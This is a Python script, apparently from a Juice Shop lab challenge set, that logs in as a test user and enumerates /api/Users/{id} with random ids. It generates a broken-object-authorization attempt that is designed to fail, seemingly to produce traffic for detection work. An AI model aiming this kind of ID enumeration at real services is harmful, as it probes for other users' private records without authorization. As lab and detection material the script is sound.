#!/usr/bin/env python3
"""
juice_challenge_12_bola_user_id_unsuccessful.py — BOLA on /api/Users (attempted, unsuccessful).

Same flow as challenge 03: a legitimate user reads their OWN record (baseline),
then enumerates /api/Users/{id} with the same valid session. The difference: the
ids here are random guesses far outside the real id space, so the API rejects
every one (404) and no other user's record is ever returned. This is the
"attacker knows the technique but cannot find a valid foreign id" pattern —
the attempt traffic is identical, the access fails.
Run: python3 juice_challenge_12_bola_user_id_unsuccessful.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import random
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="BOLA on /api/Users/{id} (unsuccessful attempt)")
    ap.add_argument("--config", default=find_config())
    ap.add_argument("--count", type=int, default=5, help="number of guessed user ids")
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    u = jc.known_users(cfg)[0]

    token = jc.login(base, u["email"], u["password"], jc.consumer_headers(812), tout)
    if not token:
        print("login failed, skipping")
        return
    hdrs = jc.auth_headers(token)

    own_id = jc.get_user_id(base, token, tout)
    print(f"authenticated as {u['email']} (own user id = {own_id})")

    if own_id:
        r = requests.get(f"{base}/api/Users/{own_id}", headers=hdrs, timeout=tout)
        print(f"baseline  GET /api/Users/{own_id} (own)     -> HTTP {r.status_code}")

    exposed = 0
    guesses = [random.randint(100000, 999999) for _ in range(args.count)]
    for i, gid in enumerate(guesses, 1):
        r = requests.get(f"{base}/api/Users/{gid}", headers=hdrs, timeout=tout)
        foreign = r.status_code == 200 and gid != own_id
        if foreign:
            exposed += 1
            try:
                body = r.json()
                print(f"bola      GET /api/Users/{gid} (guessed {i}/{args.count}) -> HTTP {r.status_code} [EXPOSED] email={body.get('email')} role={body.get('role')}")
            except ValueError:
                print(f"bola      GET /api/Users/{gid} (guessed {i}/{args.count}) -> HTTP {r.status_code} [EXPOSED] (non-JSON)")
        else:
            print(f"bola      GET /api/Users/{gid} (guessed {i}/{args.count}) -> HTTP {r.status_code}")

    if exposed:
        print(f"\nDone — {exposed} foreign user record(s) exposed to a non-owner token. (BOLA succeeded — unexpected for this script.)")
    else:
        print(f"\nDone — {args.count} guessed user id(s) probed, 0 accessible to a non-owner token. BOLA attempt unsuccessful.")


if __name__ == "__main__":
    main()
